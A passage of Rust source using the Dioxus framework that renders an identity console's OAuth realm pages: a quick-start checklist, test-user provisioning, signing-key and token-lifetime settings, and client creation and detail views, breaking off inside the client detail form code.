//! Realm User and Realm Group listing — the shared Overview/Users/Groups sections.

use dioxus::prelude::*;
use dioxus_icons::lucide::{CircleAlert, CircleCheckBig, CircleDashed, CircleSlash};
use shared::{
    DpopPolicy, LifecycleStatus, OAuthApplicationType, OAuthClientOnboardingSummary,
    OAuthClientType, RealmOnboardingState, RealmOnboardingSummary, RealmProtocolEndpoint,
    RealmSecurityConfig,
};

use crate::{
    api::identity::{
        AddOnboardingCallback, CreateOnboardingClient, CreateOnboardingCredential,
        CreateRealmGroup, CreateRealmUser, OnboardingClient, OnboardingCredential,
        ProvisionRealmUserFromManagement, ProvisionedRealmUser, RealmUserDeliveryStatus,
        UpdateOnboardingClient, UpdateRealmSecurity, add_onboarding_callback,
        add_standalone_onboarding_callback, allow_onboarding_scope,
        allow_standalone_onboarding_scope, create_onboarding_client, create_onboarding_credential,
        create_realm_group, create_realm_user, create_standalone_onboarding_client,
        create_standalone_onboarding_credential, create_standalone_realm_group,
        create_standalone_realm_user, list_onboarding_clients, list_onboarding_credentials,
        list_realm_groups, list_realm_users, list_standalone_onboarding_clients,
        list_standalone_onboarding_credentials, list_standalone_realm_groups,
        list_standalone_realm_users, list_tenant_users, provision_realm_user_from_management,
        remove_onboarding_callback, remove_standalone_onboarding_callback,
        revoke_onboarding_credential, revoke_onboarding_scope,
        revoke_standalone_onboarding_credential, revoke_standalone_onboarding_scope,
        rotate_onboarding_signing_key, rotate_standalone_onboarding_signing_key,
        standalone_realm_onboarding, start_realm_user_recovery, tenant_realm_onboarding,
        update_onboarding_client, update_onboarding_security, update_standalone_onboarding_client,
        update_standalone_onboarding_security,
    },
    components::{
        button::{Button, ButtonVariant},
        checkbox::Checkbox,
        compositions::{ErrorState, LoadingTable, StatusBadge},
        input::Input,
        select::{Select, SelectOption},
    },
    features::realm::{RealmContext, RealmSection, can, resolve_permissions},
    form_values::slug_from_name,
    routes::Route,
};

/// The first Realm screen is an integration quick-start. Only the safe onboarding projection is
/// fetched for SSR; a Client secret remains in a short-lived action signal and never joins this
/// future or hydration data.
#[component]
pub fn RealmOnboardingPage(context: RealmContext) -> Element {
    // `context` is a plain prop. Now that `ProvideRealmContext` genuinely re-renders this
    // component with a fresh `RealmContext` on Realm switch, this closure must react to it —
    // without `use_reactive!` it would stay captured on whichever Realm this component instance
    // first mounted with, even though the component itself is now provably re-invoked with the
    // new context (verified via the render-body log this fix replaces).
    let mut summary = use_server_future(use_reactive!(|context| async move {
        match context.tenant_id {
            Some(tenant) => tenant_realm_onboarding(tenant, context.realm_id).await,
            None => standalone_realm_onboarding(context.realm_id).await,
        }
    }))?;
    rsx! {
        match summary() {
            None => rsx! { LoadingTable { rows: 6 } },
            Some(Err(error)) => rsx! { ErrorState { message: crate::state::safe_error_message(&error), request_id: None } },
            Some(Ok(data)) => rsx! {
                RealmOnboardingView {
                    context: context.clone(),
                    data,
                    on_refresh: move |()| summary.restart(),
                }
            },
        }
    }
}

/// The rendering half of the Realm quick start, split out from [`RealmOnboardingPage`] so it can
/// be exercised with a constructed [`RealmOnboardingSummary`] in SSR snapshot tests without an
/// async data fetch — the fetch itself has no interesting rendering states of its own. Reloading
/// after a mutation is delegated to the parent via `on_refresh` since only it owns the
/// server-future handle.
#[component]
fn RealmOnboardingView(
    context: RealmContext,
    data: RealmOnboardingSummary,
    on_refresh: EventHandler<()>,
) -> Element {
    let mut form_error = use_signal(|| None::<String>);
    let toast_api = dioxus_primitives::toast::use_toast();
    let key_context = context.clone();
    let security_context = context.clone();
    let tenant_users_context = context.clone();
    // Audited: this only depends on `context.tenant_id`, which cannot change while
    // `RealmOnboardingView` stays mounted — switching Tenants unmounts the whole
    // `TenantRealmLayout`/`ProvideRealmContext` subtree from a different, non-nested route, so
    // this closure never needs to react to a change that can't happen here. Left as `move ||`
    // deliberately, unlike the `use_reactive!` fixes elsewhere in this file.
    let tenant_users = use_server_future(move || {
        let context = tenant_users_context.clone();
        async move {
            match context.tenant_id.clone() {
                Some(tenant_id) => list_tenant_users(tenant_id).await,
                None => Ok(Vec::new()),
            }
        }
    })?;
    let mut selected_test_user = use_signal(|| None::<String>);
    let mut provisioning_test_user = use_signal(|| false);
    let mut test_user_error = use_signal(|| None::<String>);
    let mut provisioned_test_user = use_signal(|| None::<ProvisionedRealmUser>);
    let mut resending_test_user = use_signal(|| false);
    let mut test_user_delivery = use_signal(|| None::<RealmUserDeliveryStatus>);
    let provision_context = context.clone();
    let resend_context = context.clone();
    let can_manage_security = can(&context, "realm:write");
    let mut security_editor_open = use_signal(|| false);
    let mut sec_access = use_signal(|| data.realm.security.access_token_ttl_seconds);
    let mut sec_refresh = use_signal(|| data.realm.security.refresh_token_ttl_seconds);
    let mut sec_agent = use_signal(|| data.realm.security.agent_token_ttl_seconds);
    let mut sec_code = use_signal(|| data.realm.security.authorization_code_ttl_seconds);
    let mut sec_dpop =
        use_signal(|| Some(dpop_policy_code(data.realm.security.dpop_policy).to_string()));
    let mut sec_oidc = use_signal(|| data.realm.security.oidc_enabled);
    let mut security_error = use_signal(|| None::<String>);
    let expected_revision = data.realm.revision;
    rsx! {
        header { class: "console-hero",
            div { p { class: "m-0 mb-[0.55rem] text-accent-strong text-[0.7rem] font-extrabold tracking-widest uppercase", "Realm OAuth quick start" } h1 { class: "m-0 tracking-[-0.03em]", "{data.realm.name}" } p { class: "max-w-[52rem] mt-[0.35rem] leading-[1.5]", "Configure an application connection. Realm Users are separate from management Users." } }
        }
        section { class: "rounded-lg border border-border bg-surface shadow-[var(--shadow)]", div { class: "flex items-center justify-between gap-4 px-[1.1rem] py-4 border-b border-border", h2 { class: "m-0 text-[0.94rem]", "Connection details" } } div { class: "p-[1.1rem]", div { class: "grid grid-cols-1 sm:grid-cols-2 gap-4", for endpoint in data.endpoints.clone() { div { class: "grid content-start gap-[0.38rem]", span { "{endpoint_label(&endpoint.code)}" } if endpoint.available { code { class: "font-mono text-[0.76rem]", "{endpoint.url.clone().unwrap_or_default()}" } } else { span { class: "text-text-muted text-[0.72rem] leading-[1.4]", "Unavailable until the Realm is ready" } } } } } } }
        section { class: "rounded-lg border border-border bg-surface shadow-[var(--shadow)]", style: "margin-top: 1rem",
            div { class: "flex items-center justify-between gap-4 px-[1.1rem] py-4 border-b border-border", h2 { class: "m-0 text-[0.94rem]", "Readiness checklist" } }
            div { class: "p-[1.1rem]",
                ul { class: "onboarding-checklist", for item in data.checklist.clone() {
                    li { class: "onboarding-checklist-item",
                        div { class: "onboarding-checklist-heading",
                            strong { "{checklist_title(&item.code)}" }
                            span { class: "onboarding-checklist-status", "data-state": checklist_state_tone(item.state),
                                match item.state {
                                    RealmOnboardingState::Complete => rsx! { CircleCheckBig { size: "14px", stroke: "currentColor" } },
                                    RealmOnboardingState::Incomplete => rsx! { CircleDashed { size: "14px", stroke: "currentColor" } },
                                    RealmOnboardingState::Blocked => rsx! { CircleAlert { size: "14px", stroke: "currentColor" } },
                                    RealmOnboardingState::NotApplicable => rsx! { CircleSlash { size: "14px", stroke: "currentColor" } },
                                }
                                span { "{checklist_state(item.state)}" }
                            }
                        }
                        p { "{item.explanation}" }
                        if item.code == "test_user" && context.tenant_id.is_some() && can(&context, "user:write") && (item.state == RealmOnboardingState::Incomplete || provisioned_test_user().is_some()) {
                            div { class: "onboarding-test-user",
                                if let Some(user) = provisioned_test_user() {
                                    p { class: "text-text-muted text-[0.72rem] leading-[1.4]",
                                        "Provisioned Realm User "
                                        strong { "{user.display_name}" }
                                        ". This is a separate application identity from any management User and grants no Realm administration. "
                                        "{test_user_delivery_status(test_user_delivery().unwrap_or_else(|| user.delivery.clone()))}"
                                    }
                                    Button {
                                        variant: ButtonVariant::Secondary,
                                        r#type: "button",
                                        disabled: resending_test_user(),
                                        onclick: {
                                            let context = resend_context.clone();
                                            let realm_user_id = user.id.clone();
                                            move |_| {
                                                let Some(tenant_id) = context.tenant_id.clone() else { return; };
                                                let realm_id = context.realm_id.clone();
                                                let realm_user_id = realm_user_id.clone();
                                                resending_test_user.set(true);
                                                test_user_error.set(None);
                                                spawn(async move {
                                                    match start_realm_user_recovery(tenant_id, realm_id, realm_user_id).await {
                                                        Ok(started) => test_user_delivery.set(Some(started.delivery)),
                                                        Err(error) => test_user_error.set(Some(crate::state::safe_error_message(&error))),
                                                    }
                                                    resending_test_user.set(false);
                                                });
                                            }
                                        },
                                        if resending_test_user() { "Resending…" } else { "Resend activation link" }
                                    }
                                    FormError { message: test_user_error() }
                                } else {
                                    form {
                                        onsubmit: {
                                            let context = provision_context.clone();
                                            move |event| {
                                            event.prevent_default();
                                            let Some(user_id) = selected_test_user() else {
                                                test_user_error.set(Some("Select a management user to provision.".to_string()));
                                                return;
                                            };
                                            test_user_error.set(None);
                                            let context = context.clone();
                                            provisioning_test_user.set(true);
                                            spawn(async move {
                                                let Some(tenant_id) = context.tenant_id.clone() else { return; };
                                                let result = provision_realm_user_from_management(tenant_id, context.realm_id.clone(), ProvisionRealmUserFromManagement { user_id }).await;
                                                match result {
                                                    Ok(user) => {
                                                        provisioned_test_user.set(Some(user));
                                                        on_refresh.call(());
                                                    }
                                                    Err(error) => test_user_error.set(Some(crate::state::safe_error_message(&error))),
                                                }
                                                provisioning_test_user.set(false);
                                            });
                                            }
                                        },
                                        div { class: "grid grid-cols-1 sm:grid-cols-2 gap-4",
                                            label { class: "grid content-start gap-[0.38rem]",
                                                span { "Management user" }
                                                Select::<String> {
                                                    value: ReadSignal::new(selected_test_user),
                                                    placeholder: "Select a management user".to_string(),
                                                    aria_label: "Management user",
                                                    on_value_change: move |value: Option<String>| selected_test_user.set(value),
                                                    match tenant_users() {
                                                        Some(Ok(items)) => rsx! {
                                                            for (index , candidate) in items.into_iter().enumerate() {
                                                                SelectOption::<String> {
                                                                    key: "{candidate.user_id}",
                                                                    index,
                                                                    value: candidate.user_id.clone(),
                                                                    text_value: candidate.display_name.clone(),
                                                                    "{candidate.display_name}"
                                                                }
                                                            }
                                                        },
                                                        _ => rsx! {},
                                                    }
                                                }
                                            }
                                        }
                                        FormError { message: test_user_error() }
                                        div { class: "flex justify-end gap-[0.65rem] mt-[1.2rem] pt-4 border-t border-border",
                                            Button { r#type: "submit", disabled: provisioning_test_user(),
                                                if provisioning_test_user() { "Provisioning…" } else { "Provision test Realm User" }
                                            }
                                        }
                                        p { class: "text-text-muted text-[0.72rem] leading-[1.4]", "Creates a separate Realm User using the selected management User's verified email as initial profile data — it shares no identifier, credential, session, or permission with that management User." }
                                        p { class: "text-text-muted text-[0.72rem] leading-[1.4]", "In local development, the activation link is printed to the API server console instead of being emailed." }
                                    }
                                }
                            }
                        } else if let Some(action) = item.action {
                            match action.as_str() {
                                "users" => rsx! {
                                    p { class: "text-text-muted text-[0.72rem] leading-[1.4]",
                                        "Next: "
                                        match context.tenant_id.clone() {
                                            Some(tenant_id) => rsx! { Link { to: Route::TenantRealmUsers { tenant_id, realm_id: context.realm_id.clone() }, "{checklist_action(&action)}" } },
                                            None => rsx! { Link { to: Route::StandaloneRealmUsers { realm_id: context.realm_id.clone() }, "{checklist_action(&action)}" } },
                                        }
                                    }
                                },
                                "clients" => rsx! {
                                    p { class: "text-text-muted text-[0.72rem] leading-[1.4]",
                                        "Next: "
                                        match context.tenant_id.clone() {
                                            Some(tenant_id) => rsx! { Link { to: Route::TenantRealmClients { tenant_id, realm_id: context.realm_id.clone() }, "{checklist_action(&action)}" } },
                                            None => rsx! { Link { to: Route::StandaloneRealmClients { realm_id: context.realm_id.clone() }, "{checklist_action(&action)}" } },
                                        }
                                    }
                                },
                                "resources" => rsx! {
                                    p { class: "text-text-muted text-[0.72rem] leading-[1.4]",
                                        "Next: "
                                        match context.tenant_id.clone() {
                                            Some(tenant_id) => rsx! { Link { to: Route::TenantRealmResources { tenant_id, realm_id: context.realm_id.clone() }, "{checklist_action(&action)}" } },
                                            None => rsx! { Link { to: Route::StandaloneRealmResources { realm_id: context.realm_id.clone() }, "{checklist_action(&action)}" } },
                                        }
                                    }
                                },
                                _ => rsx! { p { class: "text-text-muted text-[0.72rem] leading-[1.4]", "Next: {checklist_action(&action)}" } },
                            }
                        }
                    }
                } }
            }
        }
        if data.active_signing_key_count == 0 && can(&context, "keys:rotate") { section { class: "rounded-lg border border-border bg-surface shadow-[var(--shadow)]", style: "margin-top: 1rem", div { class: "flex items-center justify-between gap-4 px-[1.1rem] py-4 border-b border-border", h2 { class: "m-0 text-[0.94rem]", "Activate signing" } } div { class: "p-[1.1rem]", p { "Generate an ES256 signing key using the configured local development backend." } Button { onclick: move |_| { let context=key_context.clone(); spawn(async move { let result=match context.tenant_id { Some(tenant)=>rotate_onboarding_signing_key(tenant,context.realm_id).await, None=>rotate_standalone_onboarding_signing_key(context.realm_id).await }; match result { Ok(_)=>{ form_error.set(None); toast_api.success("Signing key generated".to_string(), dioxus_primitives::toast::ToastOptions::new().description("The Realm can now issue signed tokens.")); on_refresh.call(()); }, Err(error)=>form_error.set(Some(crate::state::safe_error_message(&error))), } }); }, "Generate signing key" } FormError { message: form_error() } } } }
        section { class: "rounded-lg border border-border bg-surface shadow-[var(--shadow)]", style: "margin-top: 1rem",
            div { class: "flex items-center justify-between gap-4 px-[1.1rem] py-4 border-b border-border",
                h2 { class: "m-0 text-[0.94rem]", "Token security" }
                if can_manage_security {
                    Button { onclick: move |_| security_editor_open.set(!security_editor_open()),
                        if security_editor_open() { "Close advanced settings" } else { "Advanced settings" }
                    }
                }
            }
            div { class: "p-[1.1rem]",
                p { "Access token lifetime: {data.realm.security.access_token_ttl_seconds} seconds" }
                p { "Refresh token lifetime: {data.realm.security.refresh_token_ttl_seconds} seconds. Rotation is required." }
                if can_manage_security && security_editor_open() {
                    form { onsubmit: move |event| {
                            event.prevent_default();
                            security_error.set(None);
                            let security = RealmSecurityConfig {
                                oidc_enabled: sec_oidc(),
                                access_token_ttl_seconds: sec_access(),
                                refresh_token_ttl_seconds: sec_refresh(),
                                agent_token_ttl_seconds: sec_agent(),
                                authorization_code_ttl_seconds: sec_code(),
                                refresh_token_rotation: true,
                                dpop_policy: parse_dpop_policy(&sec_dpop().unwrap_or_default()),
                            };
                            let context = security_context.clone();
                            spawn(async move {
                                let input = UpdateRealmSecurity { expected_revision, security };
                                let result = match context.tenant_id.clone() {
                                    Some(tenant) => update_onboarding_security(tenant, context.realm_id.clone(), input).await,
                                    None => update_standalone_onboarding_security(context.realm_id.clone(), input).await,
                                };
                                match result {
                                    Ok(_) => { security_editor_open.set(false); on_refresh.call(()); }
                                    Err(error) => security_error.set(Some(crate::state::safe_error_message(&error))),
                                }
                            });
                        },
                        div { class: "grid grid-cols-1 sm:grid-cols-2 gap-4",
                            label { class: "grid content-start gap-[0.38rem]", span { "Access token lifetime (seconds)" } Input { r#type: "number", min: "60", max: "3600", value: "{sec_access}", oninput: move |event: FormEvent| { if let Ok(value) = event.value().parse() { sec_access.set(value); } } } }
                            label { class: "grid content-start gap-[0.38rem]", span { "Refresh token lifetime (seconds)" } Input { r#type: "number", min: "300", max: "31536000", value: "{sec_refresh}", oninput: move |event: FormEvent| { if let Ok(value) = event.value().parse() { sec_refresh.set(value); } } } }
                            label { class: "grid content-start gap-[0.38rem]", span { "Agent token lifetime (seconds)" } Input { r#type: "number", value: "{sec_agent}", oninput: move |event: FormEvent| { if let Ok(value) = event.value().parse() { sec_agent.set(value); } } } }
                            label { class: "grid content-start gap-[0.38rem]", span { "Authorization code lifetime (seconds)" } Input { r#type: "number", value: "{sec_code}", oninput: move |event: FormEvent| { if let Ok(value) = event.value().parse() { sec_code.set(value); } } } }
                            label { class: "grid content-start gap-[0.38rem]", span { "DPoP policy" }
                                Select::<String> {
                                    value: ReadSignal::new(sec_dpop),
                                    aria_label: "DPoP policy",
                                    on_value_change: move |value: Option<String>| sec_dpop.set(value),
                                    SelectOption::<String> { index: 0usize, value: "optional".to_string(), text_value: "Optional".to_string(), "Optional" }
                                    SelectOption::<String> { index: 1usize, value: "required_for_agents".to_string(), text_value: "Required for agent tokens".to_string(), "Required for agent tokens" }
                                    SelectOption::<String> { index: 2usize, value: "required".to_string(), text_value: "Required for every token".to_string(), "Required for every token" }
                                }
                            }
                            label { class: "field-inline", Checkbox { checked: sec_oidc(), on_checked_change: move |value: bool| sec_oidc.set(value) } span { "Enable OIDC ID tokens and UserInfo" } }
                            label { class: "field-inline", Checkbox { checked: true, disabled: true } span { "Refresh-token rotation is always required" } }
                        }
                        FormError { message: security_error() }
                        div { class: "flex justify-end gap-[0.65rem] mt-[1.2rem] pt-4 border-t border-border", Button { r#type: "submit", "Save advanced settings" } }
                    }
                }
            }
        }
    }
}

/// The dedicated OAuth Client destination: the same four-preset creation experience and Client
/// editor list that used to live inline on the Realm quick start, now reachable on its own so it
/// is not just an anchor link off Overview (`realm-oauth-onboarding` spec, "Navigate Realm-owned
/// OAuth administration separately from management administration"). It fetches the same bounded
/// onboarding projection Overview does — this page needs its `resource_scopes`, issuer, and
/// protocol endpoints for the "Run this flow" examples, not new API surface.
#[component]
pub fn RealmClientsPage(context: RealmContext) -> Element {
    // `context.realm_id` changes on a sidebar Realm switch while this component stays mounted
    // (same reachability as `RealmOnboardingPage`'s future) — see the comment there.
    let mut summary = use_server_future(use_reactive!(|context| async move {
        match context.tenant_id.clone() {
            Some(tenant) => tenant_realm_onboarding(tenant, context.realm_id).await,
            None => standalone_realm_onboarding(context.realm_id).await,
        }
    }))?;
    rsx! {
        match summary() {
            None => rsx! { LoadingTable { rows: 6 } },
            Some(Err(error)) => rsx! { ErrorState { message: crate::state::safe_error_message(&error), request_id: None } },
            Some(Ok(data)) => rsx! {
                RealmClientsView {
                    context: context.clone(),
                    data,
                    on_refresh: move |()| summary.restart(),
                }
            },
        }
    }
}

#[component]
fn RealmClientsView(
    context: RealmContext,
    data: RealmOnboardingSummary,
    on_refresh: EventHandler<()>,
) -> Element {
    let mut form_error = use_signal(|| None::<String>);
    let mut created_secret = use_signal(|| None::<String>);
    let mut created_client = use_signal(|| None::<OnboardingClient>);
    let mut create_name = use_signal(String::new);
    let mut create_type = use_signal(|| "native".to_string());
    let mut callback = use_signal(String::new);
    let creation_context = context.clone();
    let secret_context = context.clone();
    rsx! {
        header { class: "console-hero",
            div {
                p { class: "m-0 mb-[0.55rem] text-accent-strong text-[0.7rem] font-extrabold tracking-widest uppercase", "Realm OAuth administration" }
                h1 { class: "m-0 text-[clamp(1.45rem,2vw,2rem)] tracking-[-0.03em]", "OAuth Clients" }
                p { class: "max-w-208 mt-[0.35rem] text-text-muted leading-[1.5]", "Applications and services that authenticate to \"{data.realm.name}\"." }
            }
        }
        section { class: "rounded-lg border border-border bg-surface shadow-[var(--shadow)]", div { class: "flex items-center justify-between gap-4 px-[1.1rem] py-4 border-b border-border", h2 { class: "m-0 text-[0.94rem]", "Create an OAuth application" } } div { class: "p-[1.1rem]",
            p { class: "text-text-muted text-[0.72rem] leading-[1.4]", "Choose the use case that matches this application. Auth360 derives the safe OAuth defaults for it." }
            div { class: "preset-card-grid", style: "margin: .75rem 0 1.1rem",
                for (code , title , description) in [
                    ("native", "Native app", "Mobile or desktop app that cannot keep a secret. Public client, authorization code with S256 PKCE."),
                    ("single_page_web", "Single-page web app", "Browser-only app that cannot keep a secret. Public client, authorization code with S256 PKCE."),
                    ("regular_web", "Regular web app", "Server-rendered app that can keep a secret. Confidential client with a one-time client secret."),
                    ("machine_to_machine", "Machine-to-machine", "Service, daemon, or agent acting for itself. Confidential client, no callback or Realm User."),
                ] {
                    {
                        let value = code.to_string();
                        let onchange_value = value.clone();
                        rsx! {
                            label {
                                class: if create_type() == code { "preset-card is-selected" } else { "preset-card" },
                                input {
                                    r#type: "radio",
                                    name: "application_type",
                                    value: "{code}",
                                    checked: create_type() == code,
                                    onchange: move |_| create_type.set(onchange_value.clone()),
                                }
                                strong { "{title}" }
                                p { class: "text-text-muted text-[0.72rem] leading-[1.4]", "{description}" }
                            }
                        }
                    }
                }
            }
            form { onsubmit: move |event| {
                    event.prevent_default();
                    form_error.set(None);
                    let kind = match create_type().as_str() { "native" => shared::OAuthApplicationType::Native, "single_page_web" => shared::OAuthApplicationType::SinglePageWeb, "regular_web" => shared::OAuthApplicationType::RegularWeb, _ => shared::OAuthApplicationType::MachineToMachine };
                    let needs_callback = kind != shared::OAuthApplicationType::MachineToMachine;
                    let trimmed_callback = callback().trim().to_owned();
                    if needs_callback && trimmed_callback.is_empty() {
                        form_error.set(Some("An exact callback URI is required for this application type.".to_string()));
                        return;
                    }
                    let input = CreateOnboardingClient { name: create_name().trim().to_owned(), application_type: kind, callback_uri: needs_callback.then_some(trimmed_callback), require_dpop: false };
                    let context = creation_context.clone();
                    spawn(async move {
                        let realm_id = context.realm_id.clone();
                        let tenant = context.tenant_id.clone();
                        let result = match tenant { Some(tenant) => create_onboarding_client(tenant, realm_id, input).await, None => create_standalone_onboarding_client(realm_id, input).await };
                        match result {
                            Ok(client) => {
                                create_name.set(String::new());
                                callback.set(String::new());
                                created_secret.set(None);
                                created_client.set(Some(client));
                                on_refresh.call(());
                            }
                            Err(error) => form_error.set(Some(crate::state::safe_error_message(&error))),
                        }
                    });
                },
                div { class: "grid grid-cols-1 sm:grid-cols-2 gap-4",
                    label { class: "grid content-start gap-[0.38rem]", span { "Application name" } Input { required: true, value: create_name, oninput: move |event: FormEvent| create_name.set(event.value()) } }
                    if create_type() != "machine_to_machine" {
                        label { class: "grid content-start gap-[0.38rem]", span { "Exact callback URI" } Input { class: "font-mono text-[0.76rem]", required: true, value: callback, oninput: move |event: FormEvent| callback.set(event.value()), placeholder: "http://localhost:3000/callback" } }
                    }
                }
                FormError { message: form_error() }
                div { class: "flex justify-end gap-[0.65rem] mt-[1.2rem] pt-4 border-t border-border", Button { r#type: "submit", "Create application" } }
            }
            if let Some(client) = created_client() {
                div { class: "notice", role: "status",
                    p { "Created \"{client.name}\". Client ID: " code { class: "font-mono text-[0.76rem]", "{client.id}" } }
                    if client.client_type == shared::OAuthClientType::Confidential {
                        if created_secret().is_none() {
                            {
                                let context = secret_context.clone();
                                let client_id = client.id.clone();
                                rsx! {
                                    Button {
                                        onclick: move |_| {
                                            let context = context.clone();
                                            let client_id = client_id.clone();
                                            spawn(async move {
                                                let realm_id = context.realm_id.clone();
                                                let result = match context.tenant_id.clone() {
                                                    Some(tenant) => create_onboarding_credential(tenant, realm_id, client_id, CreateOnboardingCredential { expires_at: None }).await,
                                                    None => create_standalone_onboarding_credential(realm_id, client_id, CreateOnboardingCredential { expires_at: None }).await,
                                                };
                                                match result {
                                                    Ok(value) => created_secret.set(Some(value.secret.0)),
                                                    Err(error) => form_error.set(Some(crate::state::safe_error_message(&error))),
                                                }
                                            });
                                        },
                                        "Create one-time client secret"
                                    }
                                }
                            }
                        } else {
                            p { class: "text-text-muted text-[0.72rem] leading-[1.4]", "The one-time secret was already shown below. Create a new credential from the Client's advanced settings if it was lost." }
                        }
                    }
                }
            }
            if let Some(secret) = created_secret() { div { class: "notice", role: "status", p { "Copy this client secret now; it cannot be shown again." } code { class: "font-mono text-[0.76rem]", "{secret}" } } }
        } }
        if data.clients.is_empty() {
            section { class: "rounded-lg border border-border bg-surface shadow-[var(--shadow)]", style: "margin-top: 1rem", div { class: "p-[1.1rem]", p { "No applications are configured yet." } } }
        } else {
            section { class: "rounded-lg border border-border bg-surface shadow-[var(--shadow)]", style: "margin-top: 1rem",
                div { class: "flex items-center justify-between gap-4 px-[1.1rem] py-4 border-b border-border", h2 { class: "m-0 text-[0.94rem]", "OAuth applications" } }
                div { class: "p-[1.1rem]",
                    ul { class: "onboarding-checklist",
                        for client in data.clients.clone() {
                            ClientRow {
                                key: "{client.id}",
                                context: context.clone(),
                                summary: client,
                            }
                        }
                    }
                }
            }
        }
    }
}

/// The one place a form-submission failure — a stale revision conflict or a rejected value — is
/// rendered, shared by every onboarding form so a safe-error-message string always reaches the
/// browser through the same accessible markup.
#[component]
fn FormError(message: Option<String>) -> Element {
    rsx! {
        if let Some(message) = message {
            p { class: "text-danger text-[0.76rem]", role: "alert", "{message}" }
        }
    }
}

/// A single OAuth application row on the Realm overview: its bounded summary plus a link to its
/// dedicated detail page. Full protocol detail (grant types, auth method, callbacks, credentials,
/// allowed scopes) is not present in the bounded [`OAuthClientOnboardingSummary`], so it is
/// fetched only on that page rather than growing the always-fetched onboarding payload.
#[component]
fn ClientRow(context: RealmContext, summary: OAuthClientOnboardingSummary) -> Element {
    rsx! {
        li { class: "onboarding-checklist-item",
            div { class: "onboarding-checklist-heading",
                strong { "{summary.name}" }
                span { class: "text-text-muted text-[0.72rem] leading-[1.4]", "{application_type_label(summary.application_type)} · {lifecycle_label(summary.status)}" }
            }
            p { "{summary.callback_count} callback URI(s) · {summary.credential_count} active credential(s) · {summary.allowed_scope_count} allowed scope(s)" }
            match context.tenant_id.clone() {
                Some(tenant_id) => rsx! { Link { class: "button", to: Route::TenantRealmClient { tenant_id, realm_id: context.realm_id.clone(), client_id: summary.id.clone() }, "Manage" } },
                None => rsx! { Link { class: "button", to: Route::StandaloneRealmClient { realm_id: context.realm_id.clone(), client_id: summary.id.clone() }, "Manage" } },
            }
        }
    }
}

/// The dedicated Client detail page (`realm-oauth-onboarding` spec, "give every Client and
/// Resource Server a dedicated detail page"): the effective-configuration editor the list's old
/// inline "Manage" panel held, plus lifecycle actions that panel could not reach — removing a
/// callback, creating a further credential, listing and revoking credentials, and granting or
/// revoking the Client's allowed scopes.
#[component]
pub fn RealmClientDetailPage(context: RealmContext, client_id: String) -> Element {
    // `context.realm_id` changes on a sidebar Realm switch and `client_id` changes when
    // navigating between two Clients' detail pages, both while this component stays mounted —
    // see the comment on `RealmOnboardingPage`'s future.
    let mut summary = use_server_future(use_reactive!(|context| async move {
        match context.tenant_id.clone() {
            Some(tenant) => tenant_realm_onboarding(tenant, context.realm_id).await,
            None => standalone_realm_onboarding(context.realm_id).await,
        }
    }))?;
    let mut client = use_server_future(use_reactive!(|context, client_id| async move {
        match context.tenant_id.clone() {
            Some(tenant) => list_onboarding_clients(tenant, context.realm_id.clone()).await,
            None => list_standalone_onboarding_clients(context.realm_id.clone()).await,
        }
        .map(|clients| clients.into_iter().find(|found| found.id == client_id))
    }))?;
    let mut credentials = use_server_future(use_reactive!(|context, client_id| async move {
        match context.tenant_id.clone() {
            Some(tenant) => list_onboarding_credentials(tenant, context.realm_id, client_id).await,
            None => list_standalone_onboarding_credentials(context.realm_id, client_id).await,
        }
    }))?;
    rsx! {
        match (summary(), client(), credentials()) {
            (Some(Ok(data)), Some(Ok(Some(found))), Some(Ok(creds))) => rsx! {
                RealmClientDetailView {
                    context: context.clone(),
                    data,
                    client: found,
                    credentials: creds,
                    on_refresh: move |()| {
                        summary.restart();
                        client.restart();
                        credentials.restart();
                    },
                }
            },
            (Some(Ok(_)), Some(Ok(None)), _) => rsx! {
                ErrorState { message: "This application could not be found. It may have been removed.".to_string(), request_id: None }
            },
            (Some(Err(error)), _, _) | (_, Some(Err(error)), _) | (_, _, Some(Err(error))) => rsx! {
                ErrorState { message: crate::state::safe_error_message(&error), request_id: None }
            },
            _ => rsx! { LoadingTable { rows: 6 } },
        }
    }
}

#[component]
fn RealmClientDetailView(
    context: RealmContext,
    data: RealmOnboardingSummary,
    client: OnboardingClient,
    credentials: Vec<OnboardingCredential>,
    on_refresh: EventHandler<()>,
) -> Element {
    let mut current = use_signal(|| client.clone());
    let mut creds = use_signal(|| credentials.clone());
    let mut form_error = use_signal(|| None::<String>);
    let mut callback_error = use_signal(|| None::<String>);
    let mut credential_error = use_signal(|| None::<String>);
    let mut scope_error = use_signal(|| None::<String>);
    let mut created_secret = use_signal(|| None::<String>);
    let mut name = use_signal(|| client.name.clone());
    let mut status_code = use_signal(|| Some(lifecycle_code(client.status).to_string()));
    let mut app_type_code =
        use_signal(|| Some(application_type_code(client.application_type).to_string()));
    let mut client_type_confidential =
        use_signal(|| client.client_type == OAuthClientType::Confidential);
    let mut auth_method_code =
        use_signal(|| Some(auth_method_code_str(client.token_endpoint_auth_method).to_string()));
    let mut grant_auth_code =
        use_signal(|| client.grant_types.iter().any(|g| g == "authorization_code"));
    let mut grant_refresh = use_signal(|| client.grant_types.iter().any(|g| g == "refresh_token"));
    let mut grant_client_credentials =
        use_signal(|| client.grant_types.iter().any(|g| g == "client_credentials"));
    let mut require_pkce = use_signal(|| client.require_pkce);
    let mut require_dpop = use_signal(|| client.require_dpop);
    let mut new_callback = use_signal(String::new);
    let mut grant_scope_id = use_signal(|| None::<String>);
    let mut flow_scope_id = use_signal(|| {
        data.resource_scopes
            .first()
            .map(|scope| scope.scope_id.clone())
    });

    let can_manage = can(&context, "realm:write");
    let client_id = client.id.clone();
    let active_credential_count = creds()
        .iter()
        .filter(|credential| credential.revoked_at.is_none())
        .count();

    let update_context = context.clone();
    let update_client_id = client_id.clone();
    let callback_context = context.clone();
    let callback_client_id = client_id.clone();
    let remove_callback_context = context.clone();
    let remove_callback_client_id = client_id.clone();
    let credential_context = context.clone();
    let credential_client_id = client_id.clone();
    let revoke_credential_context = context.clone();
    let revoke_credential_client_id = client_id.clone();
    let grant_context = context.clone();
    let grant_client_id = client_id.clone();
    let revoke_scope_context = context.clone();
    let revoke_scope_client_id = client_id.clone();

    let mut hydrate_form = move |found: &OnboardingClient| {
        name.set(found.name.clone());
        status_code.set(Some(lifecycle_code(found.status).to_string()));
        app_type_code.set(Some(
            application_type_code(found.application_type).to_string(),
        ));
        client_type_confidential.set(found.client_type == OAuthClientType::Confidential);
        auth_method_code.set(Some(
            auth_method_code_str(found.token_endpoint_auth_method).to_string(),
        ));
        grant_auth_code.set(found.grant_types.iter().any(|g| g == "authorization_code"));
        grant_refresh.set(found.grant_types.iter().any(|g| g == "refresh_token"));
